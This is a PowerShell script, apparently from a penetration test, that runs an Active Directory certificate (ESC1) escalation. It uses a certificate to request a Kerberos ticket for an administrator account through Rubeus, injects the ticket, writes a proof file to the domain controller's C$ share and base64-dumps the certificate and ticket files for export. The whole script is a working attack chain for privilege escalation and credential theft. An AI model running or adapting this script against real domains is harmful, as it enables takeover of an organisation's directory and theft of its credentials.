$ErrorActionPreference='Continue'
$r=@()
$r+="=== SAN"
$r+=(& certutil -dump C:\Temp\ad.pem 2>&1 | Select-String -Pattern 'Subject Alternative|Other Name|Principal Name|Subject:|NotAfter|Certificate Template' -Context 0,2 | % { $_.Line + ' || ' + ($_.Context.PostContext -join ' ') })
$r+="=== PURGE"
$r+=(klist purge 2>&1 | Out-String)
$r+="=== ASKTGT"
$r+=(& C:\Temp\Rubeus.exe asktgt /user:adm.r.cruz /certificate:C:\Temp\ad.pfx /password:<PFX file password> /domain:corp.mizanchain.com /dc:10.10.1.10 /outfile:C:\Temp\ad2.kirbi /ptt /nowrap 2>&1 | Select-String -Pattern 'Action|UserName|ServiceName|EndTime|RenewTime|LUID|STATUS|\[!\]|Base64' | % { $_.Line })
$r+="=== KLIST_FULL"
$r+=(klist 2>&1 | Out-String)
$r+="=== MARKER"
Remove-Item \\dc01\C$\Windows\Temp\artex_esc1_marker2.txt -ErrorAction SilentlyContinue
"ARTEX-ESC1-PKINIT-PROOF " + (Get-Date -Format o) | Out-File -Encoding ascii \\dc01\C$\Windows\Temp\artex_esc1_marker2.txt
$r+="mk_rc=$LASTEXITCODE"
$r+=(Get-Content \\dc01\C$\Windows\Temp\artex_esc1_marker2.txt)
$r+="=== DIR"
$r+=(dir \\dc01\C$ | Select-Object -First 4 | Out-String)
$r+="KIRBISIZE " + (Get-Item C:\Temp\ad2.kirbi).Length + " SHA256 " + (Get-FileHash C:\Temp\ad2.kirbi -Algorithm SHA256).Hash
$r -join "`r`n" | Out-File -Encoding utf8 C:\Temp\rep2.txt
"REPLEN " + (Get-Item C:\Temp\rep2.txt).Length
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Temp\rep2.txt'))
"=== PEMB64"
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Temp\ad.pem'))
"=== KIRBIB64"
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Temp\ad2.kirbi'))